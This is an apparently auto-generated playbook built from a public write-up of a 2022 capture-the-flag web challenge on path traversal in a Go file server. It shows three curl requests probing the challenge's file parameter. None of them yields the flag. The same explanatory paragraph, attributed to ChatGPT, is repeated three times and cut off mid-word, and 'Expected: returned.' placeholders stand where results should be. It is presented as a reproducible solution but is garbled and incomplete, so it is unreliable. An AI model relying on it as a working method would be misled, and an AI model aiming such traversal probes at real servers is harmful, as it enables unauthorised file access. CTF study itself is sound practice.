# Go through the hole

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B63275E4CC5226D1`
> Repository: Dvd848/CTFs
> Original path: 2022_IntentCTF/Go_through_the_hole.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2022_IntentCTF/Go_through_the_hole.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** 2022 IntentCTF
**Difficulty:** 

## Description

There is a rabbit hole that has a secret passage that leads to another world. Can you find this hidden path?

## Concept

There is a rabbit hole that has a secret passage that leads to another world. Can you find this hidden path?

## Objective

Reproduce the documented solution for Go through the hole and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

curl, strings, file

## Phases

### exploitation: Solution

Manually searching for the vulnerability in the attached code is so 2021. Let's ask ChatGPT what it is: There is a potential vulnerability in the code because the filepath.Join() function is used to construct the file path for the requested file, but this function does not validate the input file to ensure that it does not contain directory traversal sequences such as "..". This means that an attacker could potentially supply a file name that includes ".." in the query string, allowing them to a

```bash
┌──(user@kali)-[/media/sf_CTFs/intent/Go_through_the_hole]
└─$ curl -i "https://go-through-the-hole.intent.ctf.today/?file=flag.txt"
HTTP/2 401
date: Fri, 16 Dec 2022 13:20:09 GMT
content-type: text/plain; charset=utf-8
content-length: 12
strict-transport-security: max-age=15724800; includeSubDomains

Unauthorized
```

**Expected:** returned.

### exploitation: Solution (command 2)

Manually searching for the vulnerability in the attached code is so 2021. Let's ask ChatGPT what it is: There is a potential vulnerability in the code because the filepath.Join() function is used to construct the file path for the requested file, but this function does not validate the input file to ensure that it does not contain directory traversal sequences such as "..". This means that an attacker could potentially supply a file name that includes ".." in the query string, allowing them to a

```bash
┌──(user@kali)-[/media/sf_CTFs/intent/Go_through_the_hole]
└─$ curl -i "https://go-through-the-hole.intent.ctf.today/?file=flag.txt;" -s  | grep h2
      Find the secret to enter the hole!
```

**Expected:** returned.

### exploitation: Solution (command 3)

Manually searching for the vulnerability in the attached code is so 2021. Let's ask ChatGPT what it is: There is a potential vulnerability in the code because the filepath.Join() function is used to construct the file path for the requested file, but this function does not validate the input file to ensure that it does not contain directory traversal sequences such as "..". This means that an attacker could potentially supply a file name that includes ".." in the query string, allowing them to a

```bash
┌──(user@kali)-[/media/sf_CTFs/intent/Go_through_the_hole]
└─$ curl -i "https://go-through-the-hole.intent.ctf.today/access?file=flag.txt;" -s  | grep h2
      Close, but not enough!
```

**Expected:** returned.

## Source

- Repository: `Dvd848/CTFs`
- Path: `2022_IntentCTF/Go_through_the_hole.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2022_IntentCTF/Go_through_the_hole.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
